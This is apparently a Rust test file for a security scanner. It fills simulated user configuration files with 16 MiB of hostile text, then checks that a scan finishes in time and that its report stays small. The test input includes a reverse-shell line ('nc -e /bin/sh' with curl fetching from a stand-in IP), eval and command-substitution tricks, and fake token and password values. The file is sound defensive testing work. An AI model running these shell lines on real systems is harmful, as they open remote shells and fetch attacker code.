//! Every file a user owns that the scanner reads and parses, made hostile and as large as the
//! scanner reads (16 MiB): one long line or many short ones, full of what has made a parser take
//! time by the square of its length or give far more than it read (quotes and escapes, `nc` and
//! substitutions, `name=value` lists, systemd specifiers, nested XML and JSON, `getattr(`). A full
//! scan of such a computer must end in time and give a report of bounded size. Made-up files in a
//! folder; `HOSTILE_MIB` sets another size.

use scanner::config::Config;
use scanner::scan::TimeLimits;
use scanner::{run_scan, ScanOptions, SysRoot};
use std::fs;
use std::path::Path;
use std::time::Duration;

/// The files of anna's that the scanner parses, and system files any user's package or tool may
/// put there (a crontab of hers).
const FILES: &[&str] = &[
    "/home/anna/.bashrc",
    "/home/anna/.profile",
    "/home/anna/.bash_aliases",
    "/home/anna/.zshrc",
    "/home/anna/.config/fish/config.fish",
    "/home/anna/.bash_history",
    "/home/anna/.zsh_history",
    "/home/anna/.local/share/fish/fish_history",
    "/home/anna/.config/dconf/user",
    "/home/anna/.config/xfce4/xfconf/xfce-perchannel-xml/xfce4-screensaver.xml",
    "/home/anna/.config/xfce4/xfconf/xfce-perchannel-xml/xfce4-session.xml",
    "/home/anna/.config/autostart/x.desktop",
    "/home/anna/.local/share/applications/x.desktop",
    "/home/anna/.config/mimeapps.list",
    "/home/anna/.config/systemd/user/x.service",
    "/home/anna/.config/systemd/user/x.timer",
    "/home/anna/.config/environment.d/x.conf",
    "/home/anna/.pam_environment",
    "/home/anna/.ssh/authorized_keys",
    "/home/anna/.ssh/config",
    "/home/anna/.ssh/environment",
    "/home/anna/.ssh/rc",
    "/home/anna/.gitconfig",
    "/home/anna/.config/git/config",
    "/home/anna/.config/pip/pip.conf",
    "/home/anna/.npmrc",
    "/home/anna/.mozilla/firefox/p.default/prefs.js",
    "/home/anna/.mozilla/firefox/p.default/user.js",
    "/home/anna/.config/chromium/Default/Preferences",
    "/home/anna/.config/google-chrome/Default/Preferences",
    "/home/anna/.config/Code/User/settings.json",
    "/home/anna/.local/lib/python3.13/site-packages/usercustomize.py",
    "/home/anna/.xinitrc",
    "/home/anna/.xsessionrc",
    "/home/anna/.xprofile",
    "/home/anna/.config/kwinrc",
    "/home/anna/.config/ksmserverrc",
    "/home/anna/.config/plasma-workspace/env/x.sh",
    "/home/anna/.config/sway/config",
    "/home/anna/.config/hypr/hyprland.conf",
    "/home/anna/.vimrc",
    "/home/anna/.config/nvim/init.lua",
    "/var/spool/cron/crontabs/anna",
];

/// One piece of hostile text: each part has been a trap for some parser.
const PIECE: &str = concat!(
    "nc -e /bin/sh $(curl -s http://192.0.2.1/x) `id` <(wget x) ",
    "--password \"a \\\" b\" -p'x' sh -c 'eval \"$x\"' ",
    "Environment=API_TOKEN=a,password=b&token=c;secret=d?key=e ",
    "%n%i%I%h%T%V%% ",
    "<property name=\"a\" type=\"empty\"><property name=\"b\" value=\"c\"> ",
    "{\"password\":\"x\",\"a\":{\"b\":[{\"token\":\"y\"}]}} ",
    "getattr(getattr(__import__( ",
    "Exec=sh -c \"x\" [Desktop Entry] ",
    "http://user:pw@host/p?x=@other#@third ",
    "\\x41\\101\\u0041 ",
);

fn hostile(size: usize, one_line: bool) -> Vec<u8> {
    let mut text = String::with_capacity(size + PIECE.len());
    while text.len() < size {
        text.push_str(PIECE);
        if !one_line {
            text.push('\n');
        }
    }
    text.truncate(size);
    text.into_bytes()
}

fn write(root: &Path, abs: &str, content: &[u8]) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

/// The most processor time one half may take. Measured: 310 to 370 s on a desktop, 430 to 780 s on
/// the CI's machines (the larger numbers with both halves at once on two shared processors).
const LIMIT: Duration = Duration::from_secs(1800);

/// The clock time each module may take in this test. Far more than a real scan gives (ten minutes):
/// a slow or shared machine must not stop a module here. [`LIMIT`] is what says that it is too slow.
const MODULE_LIMIT: Duration = Duration::from_secs(2 * 3600);

// each file once as one long line and once as many lines; two tests, which the CI runs in a job each
#[test]
fn a_computer_full_of_hostile_user_files_is_scanned_in_time_with_a_report_of_bounded_size() {
    scan_hostile(0);
}

#[test]
fn a_computer_with_the_hostile_files_lines_and_long_lines_swapped_is_scanned_in_time_too() {
    scan_hostile(1);
}

fn scan_hostile(long_ones: usize) {
    let mib: usize = std::env::var("HOSTILE_MIB").ok().and_then(|v| v.parse().ok()).unwrap_or(16);
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", b"root:x:0:0::/root:/bin/bash\nanna:x:1000:1000::/home/anna:/bin/bash\n");
    write(root, "/usr/share/xsessions/xfce.desktop", b"[Desktop Entry]\nExec=startxfce4\n");
    let long = hostile(mib * 1024 * 1024, true);
    let lines = hostile(mib * 1024 * 1024, false);
    for (n, file) in FILES.iter().enumerate() {
        write(root, file, if n % 2 == long_ones { &long } else { &lines });
    }
    let opts = ScanOptions {
        time: TimeLimits { test_times: Some((MODULE_LIMIT, Duration::from_secs(60))), ..TimeLimits::default() },
        ..ScanOptions::default()
    };
    // in processor time of this thread, which the scan's modules run on
    let (took, report) = crate::cpu::cpu_of(|| run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {}));
    let json = serde_json::to_string(&report).expect("json");
    if std::env::var("HOSTILE_SIZES").is_ok() {
        for f in &report.findings {
            eprintln!("finding {} {}", f.rule, serde_json::to_string(f).map(|t| t.len()).unwrap_or(0));
        }
        let value = serde_json::to_value(&report).expect("value");
        for (key, v) in value.as_object().expect("object") {
            eprintln!("field {key} {}", v.to_string().len());
        }
        for (key, v) in value["inventory"].as_object().expect("inventory") {
            eprintln!("inventory {key} {}", v.to_string().len());
        }
    }
    eprintln!(
        "{} files of {mib} MiB: {took:?}, report {} bytes, {} findings",
        FILES.len(),
        json.len(),
        report.findings.len()
    );
    // the scan ends well inside the time of the nightly service, with nothing stopped for lack of time
    assert!(took < LIMIT, "{took:?}");
    assert!(report.incomplete().is_none_or(|why| !why.contains("stopped")), "{:?}", report.incomplete());
    // and its report is far smaller than what it read: no finding copies what it read
    for f in &report.findings {
        let size = serde_json::to_string(f).map(|t| t.len()).unwrap_or(0);
        assert!(size < 256 * 1024, "{} holds {size} bytes", f.rule);
    }
    assert!(json.len() < 8 * 1024 * 1024, "{} bytes", json.len());
}
